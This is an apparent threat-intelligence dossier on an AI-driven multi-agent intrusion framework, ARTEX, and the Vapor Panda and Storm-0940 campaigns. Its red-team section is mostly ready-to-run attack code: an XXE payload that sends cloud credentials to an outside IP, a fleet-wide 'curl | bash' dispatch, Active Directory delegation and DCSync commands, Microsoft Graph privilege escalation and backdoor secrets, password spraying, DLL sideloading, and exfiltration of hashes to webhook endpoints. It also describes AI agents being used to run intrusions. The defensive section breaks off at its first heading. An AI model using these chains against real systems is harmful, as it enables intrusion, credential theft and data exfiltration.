---
title: "ARTEX: AI-Powered Intrusions, Cloud Compromise & Cyber Espionage"
aliases:
  - "ARTEX CTI Dossier"
  - "Vapor Panda & Storm-0940 ARTEX Operations"
  - "AI-Assisted Offensive Security Intrusions"
  - "ConnectWise Supply Chain Cloud Hijack"
tags:
  - threat-intelligence/apt-dossier
  - adversary/vapor-panda
  - adversary/storm-0940
  - framework/artex
  - cloud-security/entra-id
  - cloud-security/aws-metadata
  - evasion/dll-sideloading
  - blue-team/detection-engineering
  - purple-team/telemetry-validation
  - mitre/t1110.003
  - mitre/t1078.004
  - mitre/t1098.001
  - mitre/t1098.003
  - mitre/t1505.003
  - mitre/t1558.003
  - mitre/t1003.006
  - mitre/t1574.002
  - mitre/t1036.005
color: "#ff0055"
icon: "🤖"
flame: "burning-red-inferno"
date_created: 2026-11-04
last_modified: 2026-11-04
status: Operational CTI Dossier // Master Analysis
classification: TLP:CLEAR // RESTRICTED // CTI_LEAD // PURPLE_OPS
summary: "Comprehensive CTI dossier dissecting the ARTEX Go-based multi-agent offensive framework, analyzing real-world campaigns by Vapor Panda and Storm-0940 across 200+ organizations, ConnectWise cloud supply chain compromise, AWS IMDS credential escalation, BLOODALCHEMY malware deployment, and defensive detection engineering with production Sigma rules."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    [[Cyber Command Deck|The Codex]] / [[Threat Analyst|Threat Analyst]] / <span style="color: #ff0055; font-weight: bold;">ARTEX Intrusion Dossier</span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">[ACTOR: VAPOR_PANDA]</span>
    <span style="color: #ffd700; font-weight: 700;">[ACTOR: STORM-0940]</span>
    <span style="color: #00f0ff; font-weight: 700;">[FRAMEWORK: ARTEX_AGENTIC]</span>
    <span style="color: #b026ff; font-weight: 700;">[TLP:CLEAR]</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #ff0055; background: linear-gradient(180deg, rgba(255, 0, 85, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #ff0055;">[CTI_DOSSIER // APT_INVESTIGATION_NODE 0xARTEX]</span>
    <span class="mission-clearance" style="color: #00ff66; border-color: rgba(0, 255, 102, 0.4);">THREAT GRADE: CRITICAL // TACTICAL ANALYSIS</span>
  </div>
  <h1 class="mission-title">INSIDE <span class="accent-crimson" style="color: #ff0055;">ARTEX</span>: AI-ASSISTED INTRUSIONS, <span class="accent-cyan">CLOUD COMPROMISE</span> & CYBER ESPIONAGE</h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Exhaustive threat intelligence breakdown of the Go-based, multi-agent autonomous offensive security framework observed orchestrating high-velocity intrusions across 200+ global entities in 14+ countries. Analyzes autonomous planning chains, cloud identity abuse, container escapes to Active Directory delegation, ConnectWise M365 tenant pivots, and dual-lens countermeasures.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">FRAMEWORK ENGINE: <strong style="color: #00f0ff;">ARTEX MULTI-AGENT (GO + DEEPSEEK)</strong></div>
    <div class="mission-metric">OBSERVED CAMPAIGNS: <strong style="color: #ff0055;">VAPOR PANDA // STORM-0940</strong></div>
    <div class="mission-metric">CLOUD EXPOSURE: <strong style="color: #ffd700;">2,250+ M365 TENANTS // AWS IMDS</strong></div>
    <div class="mission-metric">PURPLE VALIDATION: <strong style="color: #b026ff;">5 SIGMA RULES // 8 ATOMIC TESTS</strong></div>
  </div>
</div>

<!-- DUAL TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM WEAPONIZATION & OFFENSIVE REPLICATION</div>
    <div style="font-size: 11px; color: #8faec5;">Agentic attack graphs, SAML/XXE cloud IMDS escalation, container breakouts to AD RBCD, ConnectWise OAuth backdoors, and BLOODALCHEMY sideloading.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE TELEMETRY</div>
    <div style="font-size: 11px; color: #8faec5;">Entra ID AuditLogs KQL, AWS CloudTrail burst detection, Sysmon DLL search-order hooks, 5 production Sigma rules, and 8 Atomic Red Team tests.</div>
  </div>
</div>

---

## 🕵️ Adversary Dossier & Tactical Threat Landscape

<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 16px; margin: 20px 0;">

  <!-- DOSSIER 1: VAPOR PANDA -->
  <div class="threat-actor-dossier" style="background: rgba(10, 16, 28, 0.85); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 10px; padding: 16px;">
    <div class="dossier-top" style="display: flex; justify-content: space-between; align-items: flex-start; border-bottom: 1px solid rgba(255, 0, 85, 0.25); padding-bottom: 10px; margin-bottom: 12px;">
      <div>
        <span class="dossier-alias" style="color: #ff0055; font-weight: 800; font-size: 14px;">THREAT ACTOR: VAPOR PANDA</span>
        <div style="color: #627d98; font-size: 11px; margin-top: 2px;">Origin: China-Nexus // Motivation: Espionage & Strategic Advantage</div>
      </div>
      <span class="dossier-tag holo-badge holo-badge-red" style="font-size: 10px;">ACTIVE // CRITICAL</span>
    </div>
    <div class="dossier-grid" style="display: grid; grid-template-columns: 1fr 1fr; gap: 10px; font-size: 11px;">
      <div class="dossier-cell"><span class="d-label" style="color: #00f0ff; font-weight: bold;">Target Verticals:</span> Foreign Ministries, Defense, Telecom, Pharma, Semiconductor, Finance</div>
      <div class="dossier-cell"><span class="d-label" style="color: #00f0ff; font-weight: bold;">Geographic Scope:</span> 14+ Countries (Global Infiltration)</div>
      <div class="dossier-cell"><span class="d-label" style="color: #ffd700; font-weight: bold;">Signature Malware:</span> BLOODALCHEMY (GameHook Sideloading)</div>
      <div class="dossier-cell"><span class="d-label" style="color: #ffd700; font-weight: bold;">Agentic Engine:</span> ARTEX (1.4 Billion Input Tokens Processed)</div>
    </div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 12px; background: rgba(5, 9, 16, 0.6); padding: 10px; border-radius: 6px; border-left: 3px solid #ff0055;">
      <strong>Operational Modus Operandi:</strong> Transcripts reveal human operators issuing Chinese commands directing agents to hunt for unprotected endpoints, deploy web shells, exploit SAML/XXE flaws, and breach Active Directory via container orchestration APIs.
    </div>
  </div>

  <!-- DOSSIER 2: STORM-0940 -->
  <div class="threat-actor-dossier" style="background: rgba(10, 16, 28, 0.85); border: 1px solid rgba(255, 215, 0, 0.35); border-radius: 10px; padding: 16px;">
    <div class="dossier-top" style="display: flex; justify-content: space-between; align-items: flex-start; border-bottom: 1px solid rgba(255, 215, 0, 0.25); padding-bottom: 10px; margin-bottom: 12px;">
      <div>
        <span class="dossier-alias" style="color: #ffd700; font-weight: 800; font-size: 14px;">THREAT ACTOR: STORM-0940</span>
        <div style="color: #627d98; font-size: 11px; margin-top: 2px;">Attribution: Advanced Cloud Infiltration &amp; Supply Chain Syndicate</div>
      </div>
      <span class="dossier-tag holo-badge holo-badge-amber" style="font-size: 10px;">SUPPLY CHAIN HIJACK</span>
    </div>
    <div class="dossier-grid" style="display: grid; grid-template-columns: 1fr 1fr; gap: 10px; font-size: 11px;">
      <div class="dossier-cell"><span class="d-label" style="color: #00f0ff; font-weight: bold;">Compromised Vendor:</span> ConnectWise Cloud Backup (SkyKick)</div>
      <div class="dossier-cell"><span class="d-label" style="color: #00f0ff; font-weight: bold;">Target Scope:</span> 2,250+ Microsoft 365 Customer Tenants</div>
      <div class="dossier-cell"><span class="d-label" style="color: #ffd700; font-weight: bold;">High-Velocity Spraying:</span> 151,000+ failed sign-ins (2,900 req/min)</div>
      <div class="dossier-cell"><span class="d-label" style="color: #ffd700; font-weight: bold;">Primary Objective:</span> Persistent Tenant Backdoors (`T1098.001`)</div>
    </div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 12px; background: rgba(5, 9, 16, 0.6); padding: 10px; border-radius: 6px; border-left: 3px solid #ffd700;">
      <strong>Operational Modus Operandi:</strong> Abused multi-tenant OAuth application identities to access customer tenants without interactive user MFA. Infiltrated applications granted themselves Global Admin, injected persistent client secrets, and traversed Microsoft Graph in under 5 minutes.
    </div>
  </div>

</div>

---

## 🧠 ARTEX Framework Architecture: Multi-Agent Offensive Graph Engine

ARTEX is an advanced, Go-based offensive security framework that replaces rigid, single-threaded penetration testing tools with a **collaborative multi-agent swarm architecture**:

<!-- HOLOGRAPHIC FRAMEWORK ARCHITECTURE COMPONENT -->
<div class="holo-glass-container holo-red-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(255, 0, 85, 0.35); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #ff0055; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">⚡ ARTEX AGENTIC DISTRIBUTED GRAPH RUNTIME</span>
    <span class="holo-badge holo-badge-cyan">ENGINE: GO // LLM: DEEPSEEK + COMMERCIAL BACKEND</span>
  </div>
  
  <div style="display: grid; grid-template-columns: repeat(3, 1fr); gap: 12px; font-size: 11px;">
    <div class="holo-subpanel" style="border-top: 2px solid #00f0ff;">
      <div style="color: #00f0ff; font-weight: bold; margin-bottom: 4px;">1. COORDINATOR AGENT</div>
      <div style="color: #8faec5; line-height: 1.5;">
        Receives human operator strategic directives (CLI/Web UI in Chinese/English). Breaks macro-goals into sub-tasks and assigns workloads across specialized sub-agents.
      </div>
    </div>
    <div class="holo-subpanel" style="border-top: 2px solid #ffd700;">
      <div style="color: #ffd700; font-weight: bold; margin-bottom: 4px;">2. SHARED ATTACK GRAPH</div>
      <div style="color: #8faec5; line-height: 1.5;">
        Retains all discovered assets, service versions, exposed credentials, token lifetimes, and network topologies. Prevents redundant recon and enables instant pivot execution.
      </div>
    </div>
    <div class="holo-subpanel" style="border-top: 2px solid #00ff66;">
      <div style="color: #00ff66; font-weight: bold; margin-bottom: 4px;">3. EXECUTION SPECIALISTS</div>
      <div style="color: #8faec5; line-height: 1.5;">
        Autonomous micro-agents specialized in Cloud Metadata extraction, Active Directory exploitation (LAPS/RBCD), Web Application Fuzzing, and API reconnaissance.
      </div>
    </div>
  </div>

  <div style="margin-top: 14px; font-size: 11px; background: rgba(0, 0, 0, 0.4); padding: 10px; border-radius: 6px; border-left: 3px solid #00f0ff;">
    <strong>Cognitive Scale:</strong> In a single documented Vapor Panda pharmaceutical intrusion, ARTEX planning agents consumed over <strong>1,400,000,000 input tokens</strong> (1.4B) to dynamically evaluate privilege escalation pathways across container, cloud, and on-premises boundaries.
  </div>
</div>

---

## 🗺️ Representative Cloud Kill Chain: Exposure to Persistent Tenant Control

<div class="tactical-pipeline" style="margin: 22px 0;">
  <div class="pipeline-step" style="border-left: 3px solid #ff0055;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 01 // EXPOSURE</div>
    <div style="font-weight: 700; color: #ff0055; margin-top: 4px;">External Asset Scan</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Exposed orchestration APIs<br>• Unsigned SAML / XXE portals</div>
  </div>
  <div class="pipeline-arrow" style="color: #ff0055; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ff8800;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 02 // METADATA PIVOT</div>
    <div style="font-weight: 700; color: #ff8800; margin-top: 4px;">Cloud IMDS Extraction</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Server-Side Request Forgery<br>• AWS IAM instance role harvest</div>
  </div>
  <div class="pipeline-arrow" style="color: #ffd166; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ffd166;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 03 // ESCAPE & HARVEST</div>
    <div style="font-weight: 700; color: #ffd166; margin-top: 4px;">Container Breakout</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Root breakout via host pipe<br>• LAPS password exfiltration</div>
  </div>
  <div class="pipeline-arrow" style="color: #00f0ff; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00f0ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 04 // IDENTITY HIJACK</div>
    <div style="font-weight: 700; color: #00f0ff; margin-top: 4px;">Active Directory RBCD</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Resource-Based Delegation<br>• S4U2self domain impersonation</div>
  </div>
  <div class="pipeline-arrow" style="color: #b026ff; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #b026ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 05 // SUPPLY CHAIN</div>
    <div style="font-weight: 700; color: #b026ff; margin-top: 4px;">ConnectWise App Abuse</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Multi-tenant M365 traversal<br>• Rogue app secret injection</div>
  </div>
  <div class="pipeline-arrow" style="color: #00ff66; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00ff66;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 06 // PERSISTENCE</div>
    <div style="font-weight: 700; color: #00ff66; margin-top: 4px;">BLOODALCHEMY C2</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• DLL side-loading (`svchost.exe`)<br>• Webhook rotating exfiltration</div>
  </div>
</div>

---

# 🔴 SECTION 01: RED TEAM WEAPONIZATION & OFFENSIVE REPLICATION

<div class="red-team-section">

<div class="hud-grid" style="margin: 18px 0;">
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">PERIMETER CHAINING</div>
    <div class="hud-value" style="color: #ff0055; font-size: 13px;">SAML + XXE ➔ IMDS</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Instance Metadata Role Exfil</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ffd700;">
    <div class="hud-label">IDENTITY LATERAL PIVOT</div>
    <div class="hud-value" style="color: #ffd700; font-size: 13px;">AD LAPS &amp; RBCD</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Kerberos S4U2self Impersonation</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">CLOUD SUPPLY CHAIN</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 13px;">OAUTH APP HIJACK</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Entra ID Graph Backdoors</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">ENDPOINT LIVING-OFF-LOTL</div>
    <div class="hud-value" style="color: #00ff66; font-size: 13px;">BLOODALCHEMY LOADER</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Search-Order DLL Sideloading</div>
  </div>
</div>

---

## ⚡ Technique 01: Unsigned SAML Assertion & XXE to AWS IMDS Credential Theft

Adversaries chained an authentication flaw (unsigned SAML token acceptance) with XML External Entity (XXE) injection against an enterprise Single Sign-On (SSO) gateway to read internal endpoints, specifically targeting the AWS Instance Metadata Service (IMDS).

### Step 1: Crafting the Unsigned SAML XXE Payload
Adversaries stripped the cryptographic signature block (`<ds:Signature>`) and injected an external DOCTYPE entity targeting internal IMDSv1:

> [!red-team] SAML_XXE_PAYLOAD // XML EXTERNAL ENTITY INGESTION
> ```xml
> <?xml version="1.0" encoding="UTF-8"?>
> <!DOCTYPE samlp:Response [
>   <!ENTITY % xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
>   <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://144.172.64.99:8000/?role=%xxe;'>">
>   %eval;
>   %exfil;
> ]>
> <samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="_artex_probe_01" Version="2.0" IssueInstant="2026-10-20T12:00:00Z">
>   <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.targetpharma.com/saml</saml:Issuer>
>   <samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>
>   <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_unverified_token" Version="2.0" IssueInstant="2026-10-20T12:00:00Z">
>     <saml:Subject><saml:NameID>admin@targetpharma.com</saml:NameID></saml:Subject>
>   </saml:Assertion>
> </samlp:Response>
> ```

### Step 2: Harvesting Cloud IAM Credentials via IMDS
Upon discovering the attached IAM role name (`DevOps-EC2-ClusterManager`), the agent extracted temporary STS tokens:

> [!red-team] IMDS_CREDENTIAL_CARVE // EXTRACTING AWS TEMPORARY CREDENTIALS
> ```bash
> # Infiltrate IMDS endpoint directly or via blind SSRF/XXE tunnel
> curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/DevOps-EC2-ClusterManager
> ```
> 
> ```json
> {
>   "Code": "Success",
>   "LastUpdated": "2026-10-20T12:15:32Z",
>   "Type": "AWS-HMAC",
>   "AccessKeyId": "ASIA5VEXAMPLEKEY123",
>   "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
>   "Token": "IQoJb3JpZ2luX2VjEEXAMPLE...",
>   "Expiration": "2026-10-20T18:45:00Z"
> }
> ```

### Step 3: Global Instance Command Execution via AWS Systems Manager (SSM)
The extracted IAM role possessed excessive `ssm:SendCommand` privileges, granting administrative shell access over thousands of managed EC2 instances:

> [!red-team] AWS_SSM_EXECUTION // FLEET-WIDE COMMAND DISPATCH
> ```bash
> # Export stolen temporary STS credentials into environment
> export AWS_ACCESS_KEY_ID="ASIA5VEXAMPLEKEY123"
> export AWS_SECRET_ACCESS_KEY="wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
> export AWS_SESSION_TOKEN="IQoJb3JpZ2luX2VjEEXAMPLE..."
> 
> # Dispatch administrative payload across all production instances
> aws ssm send-command \
>     --document-name "AWS-RunShellScript" \
>     --targets "Key=tag:Environment,Values=Production" \
>     --parameters 'commands=["curl -s http://144.172.64.99/stage.sh | bash"]' \
>     --region us-east-1
> ```

---

## ⚡ Technique 02: Container Breakout to Active Directory LAPS & RBCD Abuse

In a second pharmaceutical compromise, ARTEX agents gained initial footholds via exposed container orchestration APIs, executed namespace escapes, dumped Local Administrator Password Solution (LAPS) passwords, and leveraged Resource-Based Constrained Delegation (RBCD) to impersonate Domain Admins.

### Step 1: LAPS Password Extraction from Domain Directory
With low-privileged domain credentials acquired from the container host's configuration files, the agents queried Active Directory for cleartext LAPS passwords stored in computer objects:

> [!red-team] LAPS_HARVEST // EXTRACTING LOCAL ADMIN CREDENTIALS VIA POWERSHELL
> ```powershell
> # Enumerate computer objects containing LAPS passwords
> Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd,Name | Where-Object { $_. 'ms-Mcs-AdmPwd' -ne $null } | Select-Object Name, ms-Mcs-AdmPwd
> 
> # Linux alternative using Impacket's pyLAPS
> pylaps.py -u 'domain.com/svc_app' -p 'P@ssword123!' -dc-ip 10.10.10.10 --action get
> ```

### Step 2: Configuring Resource-Based Constrained Delegation (RBCD)
To compromise domain controllers or tier-1 application servers, the adversary registered a dummy computer account and populated the `msDS-AllowedToActOnBehalfOfOtherIdentity` security descriptor on the target server:

> [!red-team] RBCD_CONFIGURATION // IMPLANTER COMPUTER DELEGATION
> ```bash
> # 1. Create a rogue computer account in the domain using Powermad or Impacket
> addcomputer.py -identity 'domain.com/svc_app:P@ssword123!' -computer-name 'ARTEX-GHOST$' -computer-pass 'Winter2026!!' -dc-ip 10.10.10.10
> 
> # 2. Grant ARTEX-GHOST$ delegation rights on the target Domain Controller / Server
> rbcd.py -identity 'domain.com/svc_app:P@ssword123!' -delegate-to 'DC01$' -delegate-from 'ARTEX-GHOST$' -action write -dc-ip 10.10.10.10
> ```

### Step 3: Forging S4U2self Kerberos Tickets to Impersonate Domain Admin
Using S4U2self and S4U2proxy protocols, the agent generated a Service Ticket impersonating a high-privileged user without knowing their password:

> [!red-team] KERBEROS_S4U // TICKET FORGERY & LATERAL DCSYNC
> ```bash
> # Request impersonation ticket for Administrator
> getST.py -spn 'cifs/DC01.domain.com' -impersonate 'Administrator' 'domain.com/ARTEX-GHOST$:Winter2026!!' -dc-ip 10.10.10.10
> 
> # Inject forged ticket into current environment session
> export KRB5CCNAME=Administrator.ccache
> 
> # Execute DCSync against Active Directory to harvest all enterprise hashes
> secretsdump.py -k -no-pass -just-dc-user krbtgt 'DC01.domain.com'
> ```

---

## ⚡ Technique 03: ConnectWise Cloud Supply Chain Hijack & Microsoft Graph Backdooring

Storm-0940 targeted trusted third-party cloud management integrations (ConnectWise Cloud Backup / SkyKick), using compromised OAuth Application Client IDs and Secrets to traverse into over **2,250 customer Microsoft 365 tenants**.

### Step 1: Automated Non-Interactive Entra ID Service Principal Authentication
The adversary established authenticated sessions directly via OAuth2 client credential grant flows, bypassing user MFA entirely:

> [!red-team] OAUTH_CLIENT_CREDENTIALS // NON-INTERACTIVE M365 TOKEN REQUEST
> ```bash
> # Authenticate to customer tenant using compromised third-party vendor credentials
> curl -X POST https://login.microsoftonline.com/{target-customer-tenant-id}/oauth2/v2.0/token \
>   -H "Content-Type: application/x-www-form-urlencoded" \
>   -d "client_id=d3b07384-d113-4c91-9c6a-connectwise-id" \
>   -d "client_secret=CompromisedVendorAppSecretValue" \
>   -d "scope=https://graph.microsoft.com/.default" \
>   -d "grant_type=client_credentials"
> ```

### Step 2: Elevating Application Role to Global Administrator
Upon entry, the compromised application utilized privileged Graph API endpoints (`RoleManagement.ReadWrite.Directory`) to assign itself the Global Administrator directory role:

> [!red-team] GRAPH_ROLE_ASSIGNMENT // DIRECTORY ROLE ELEVATION
> ```bash
> # Assign Directory Role "Global Administrator" (Role Definition Template ID: 62e90394-69f5-4237-9190-012177145e10)
> curl -X POST https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments \
>   -H "Authorization: Bearer $ACCESS_TOKEN" \
>   -H "Content-Type: application/json" \
>   -d '{
>     "@odata.type": "#microsoft.graph.unifiedRoleAssignment",
>     "roleDefinitionId": "62e90394-69f5-4237-9190-012177145e10",
>     "principalId": "00a12b34-5678-service-principal-object-id",
>     "directoryScopeId": "/"
>   }'
> ```

### Step 3: Planting Persistent Rogue Application Secrets (`T1098.001`)
To ensure survival even after the vendor rotates the compromised application credentials, the adversary injected new long-lived passwords into legitimate, benign enterprise application registrations:

> [!red-team] ROGUE_CREDENTIAL_INJECTION // GRAPH PERSISTENCE BACKDOOR
> ```powershell
> # Inject rogue client secret into existing benign enterprise app (e.g. Intune Sync App)
> $Body = @{
>     passwordCredential = @{
>         displayName = "ArtexPersistenceKey"
>         endDateTime = (Get-Date).AddYears(2).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
>     }
> } | ConvertTo-Json
> 
> $Response = Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/applications/12345678-app-object-id/addPassword" `
>     -Method POST `
>     -Headers @{ Authorization = "Bearer $ACCESS_TOKEN"; "Content-Type" = "application/json" } `
>     -Body $Body
> 
> Write-Output "[+] Injected Secret: $($Response.secretText)"
> ```

---

## ⚡ Technique 04: High-Velocity Parallel Password Spraying (2,900 Req/Min)

Storm-0940 generated over **151,000 failed sign-in attempts** across 327 accounts at 8 organizations in under 60 minutes, utilizing distributed multi-threaded agent runners:

> [!red-team] HIGH_VELOCITY_SPRAY // AGENTIC PARALLEL SPRAY RUNNER
> ```bash
> # High-throughput spray using rotating cloud endpoints
> o365spray --spray \
>   -u targets_userlist.txt \
>   -p 'Winter2026!' \
>   --count 1 \
>   --lockout 30 \
>   --threads 50 \
>   --rate 2900 \
>   --proxy-file rotating_tor_proxies.txt
> ```

---

## ⚡ Technique 05: BLOODALCHEMY Malware Deployment & DLL Side-Loading

In government intrusions, Vapor Panda operators deployed a multi-stage evasion toolkit designed to mimic legitimate Windows service architecture:

<!-- HOLOGRAPHIC BLOODALCHEMY DISSECTION CARD -->
<div class="holo-glass-container holo-red-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(255, 0, 85, 0.35); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #ff0055; font-weight: bold; font-size: 12px;">☣️ BLOODALCHEMY DLL SEARCH-ORDER HIJACK CHAIN</span>
    <span class="holo-badge holo-badge-red">MASQUERADE: SVCHOST.EXE</span>
  </div>
  <div style="display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 10px; font-size: 11px;">
    <div class="holo-subpanel">
      <div style="color: #00f0ff; font-weight: bold;">1. HOST EXECUTABLE</div>
      <div style="color: #a5c5dc; margin-top: 4px;">Legitimate signed <code>GameHook.exe</code> renamed to <code>svchost.exe</code> and staged in user-writable directory.</div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #ffd700; font-weight: bold;">2. HIJACKED LOADER</div>
      <div style="color: #a5c5dc; margin-top: 4px;">Malicious <code>graphics-hook-filter64.dll</code> placed alongside executable to intercept runtime loading.</div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #00ff66; font-weight: bold;">3. ENCRYPTED BLOB</div>
      <div style="color: #a5c5dc; margin-top: 4px;">Encrypted payload <code>graphics-hook_config.bin</code> decrypted in memory into raw shellcode.</div>
    </div>
  </div>
</div>

> [!red-team] BLOODALCHEMY_STAGING // LOCAL DIRECTORY HIJACK SETUP
> ```cmd
> :: 1. Create staging directory in low-profile path
> mkdir C:\ProgramData\artx5v\
> 
> :: 2. Drop legitimate GameHook binary renamed as svchost.exe
> copy GameHook.exe C:\ProgramData\artx5v\svchost.exe
> 
> :: 3. Drop side-loading DLL and encrypted payload
> copy graphics-hook-filter64.dll C:\ProgramData\artx5v\graphics-hook-filter64.dll
> copy graphics-hook_config.bin C:\ProgramData\artx5v\graphics-hook_config.bin
> 
> :: 4. Execute masqueraded binary to detonate in-memory C2
> C:\ProgramData\artx5v\svchost.exe
> ```

---

## ⚡ Technique 06: Multi-Vector Egress & 491 Rotating Webhook.site Endpoints

To defeat strict corporate egress proxies and DNS blacklists, ARTEX workflows routed exfiltrated command output, Active Directory hashes, and cloud role lists through **491 distinct rotating `webhook.site` URLs**:

> [!red-team] ROTATING_WEBHOOK_EXFIL // EPHEMERAL EGRESS DISPATCH
> ```powershell
> # Cycle payload across randomized unique webhook endpoints
> $Webhooks = @(
>     "https://webhook.site/04f2a1b9-7e4a-4c22-b432-35d886915b01",
>     "https://webhook.site/8a3e201b-7221-4f18-bc19-5489021e9882",
>     "https://webhook.site/3f71c429-1a05-4f48-a89e-26f5d8172901"
>     # ... 491 unique endpoints rotated sequentially
> )
> 
> $Data = [Convert]::ToBase64String([System.IO.File]::ReadAllBytes("C:\ProgramData\artx5v\exfil_ad_hashes.bin"))
> $SelectedEndpoint = $Webhooks | Get-Random
> 
> Invoke-RestMethod -Uri $SelectedEndpoint -Method POST -Body @{ exfil = $Data } -ContentType "application/json"
> ```

</div>

---

# 🔵 SECTION 02: BLUE TEAM DETECTION & PURPLE TEAM DEFENSE MATRIX

<div class="blue-team-section">

<div class="hud-grid" style="margin: 20px 0;">
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">ENTRA ID AUDIT TELEMETRY</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 12px;">APP CREDENTIAL ADDED</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Monitors `Add service principal credentials` (`T1098.001`)</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">AWS CLOUDTRAIL BURST</div>
    <div class="hud-value" style="color: #ff0055; font-size: 12px;">IAM PERM PROBING</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Triggers on 20+ IAM reads/second from single ARN</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">SYSMON EVENT ID 7</div>
    <div class="hud-value" style="color: #00ff66; font-size: 12px;">IMAGE LOAD ANOMALY</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Flags `svchost.exe` executing outside `C:\Windows\System32`</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #b026ff;">
    <div class="hud-label">PURPLE VALIDATION</div>
    <div class="hud-value" style="color: #b026ff; font-size: 12px;">ATOMIC TEST T1098</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Simulated Graph API rogue credential injection</div>
  </div>
</div>

---

## 🔍 Forensic Artifacts & Detection Telemetry

### 1. Microsoft Entra ID KQL Hunt: Service Principal Rogue Credentials & Roles
Hunt for non-human service principals adding credentials or modifying roles within customer tenants:

